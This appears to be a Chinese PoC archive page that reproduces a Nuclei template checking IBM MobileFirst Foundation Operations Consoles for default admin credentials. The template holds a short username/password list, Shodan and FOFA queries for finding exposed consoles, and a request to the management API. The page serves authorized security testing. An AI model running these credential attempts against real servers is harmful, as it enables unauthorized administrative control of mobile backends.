---
title: 'ibm-mfp-default-login: IBM MobileFirst Foundation - Default Credentials'
cve: ''
severity: 高危
type: ''
vendor: ibm
product: IBM MobileFirst Foundation
published: '2026-05-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-mfp-default-login.yaml
biupoc_url: https://poc.biu.life/ti/EYM34V1HBIppko5XY5vAcfoRxHme6kMM7_tIDyYaCcno3nvaOgNH0CgCCjRgB4NspdFK7ofRpZjcVgEBdbCtmUGsV44NyjU0aXT-bgLdUbBUUajXMXnaQONnwQ
references:
- https://github.com/projectdiscovery/nuclei-templates/pull/16135
- https://github.com/projectdiscovery/nuclei-templates/pull/16135/commits
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25527562503
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=server-mobilefirst-platform-cli-registering-web-applications
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=dmsps-deploying-mobilefirst-server-multiple-node-websphere-application-server-full-profile-server
- https://github.com/MobileFirst-Platform-Developer-Center/DevCenter/blob/master/tutorials/en/foundation/8.0/installation-configuration/production/server-configuration/index.md
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=dmsps-deploying-mobilefirst-application-center-single-node-websphere-application-server-liberty-profile-server
- https://www.ibm.com/docs/el/SSHS8R_8.0.0/com.ibm.worklight.installconfig.doc/install_config/t_install_mfp_server_cmdline_mode.html
---

# ibm-mfp-default-login: IBM MobileFirst Foundation - Default Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EYM34V1HBIppko5XY5vAcfoRxHme6kMM7_tIDyYaCcno3nvaOgNH0CgCCjRgB4NspdFK7ofRpZjcVgEBdbCtmUGsV44NyjU0aXT-bgLdUbBUUajXMXnaQONnwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM MobileFirst Foundation
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

Detected IBM MobileFirst Foundation Operations Console was found using default credentials. The administration REST API exposes full control over mobile application backends including adapter management, push notification infrastructure, OAuth security configuration, and application authenticity enforcement.

## PoC

```yaml
id: ibm-mfp-default-login

info:
  name: IBM MobileFirst Foundation - Default Credentials
  author: Vishal Vishwakarma
  severity: critical
  description: |
    Detected IBM MobileFirst Foundation Operations Console was found using default credentials. The administration REST API exposes full control over mobile application backends including adapter management, push notification infrastructure, OAuth security configuration, and application authenticity enforcement.
  reference:
    - https://www.ibm.com/docs/en/mfp/8.0?topic=console-mobilefirst-operations
    - https://mobilefirstplatform.ibmcloud.com/tutorials/en/foundation/8.0/installation-configuration/production/server-configuration/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-798
  metadata:
    max-request: 4
    verified: true
    vendor: ibm
    product: mobilefirst-foundation
    shodan-query: http.title:"MobileFirst Operations Console"
    fofa-query: title="MobileFirst Operations Console"
  tags: ibm,mobilefirst,default-login

http:
  - raw:
      - |
        GET /mfpadmin/management-apis/2.0/runtimes HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Accept: application/json

    payloads:
      username:
        - admin
        - demo
        - appcenteradmin
        - root
      password:
        - admin
        - demo
        - admin
        - passw0rd
    attack: pitchfork
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "productVersion"
          - "synchronizationStatus"
          - "management-apis"
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"productVersion"\s*:\s*"([^"]+)"'
# digest: 4a0a00473045022100e40ab83c8147847d7da0da201ed296e654be7520cd13226d675e32406753309102205cdf03d24ca57386f5a8018918a88f376fdb44338bdab6fb193ec68927129b7b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ibm-mfp-default-login-ibm-mobilefirst-foundation-default-credentials.yaml`](../../pocs/2026/2026_ibm-mfp-default-login-ibm-mobilefirst-foundation-default-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-mfp-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/16135
- https://github.com/projectdiscovery/nuclei-templates/pull/16135/commits
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/25527562503
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=server-mobilefirst-platform-cli-registering-web-applications
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=dmsps-deploying-mobilefirst-server-multiple-node-websphere-application-server-full-profile-server
- https://github.com/MobileFirst-Platform-Developer-Center/DevCenter/blob/master/tutorials/en/foundation/8.0/installation-configuration/production/server-configuration/index.md
- https://www.ibm.com/docs/en/mpf/8.0.0?topic=dmsps-deploying-mobilefirst-application-center-single-node-websphere-application-server-liberty-profile-server
- https://www.ibm.com/docs/el/SSHS8R_8.0.0/com.ibm.worklight.installconfig.doc/install_config/t_install_mfp_server_cmdline_mode.html
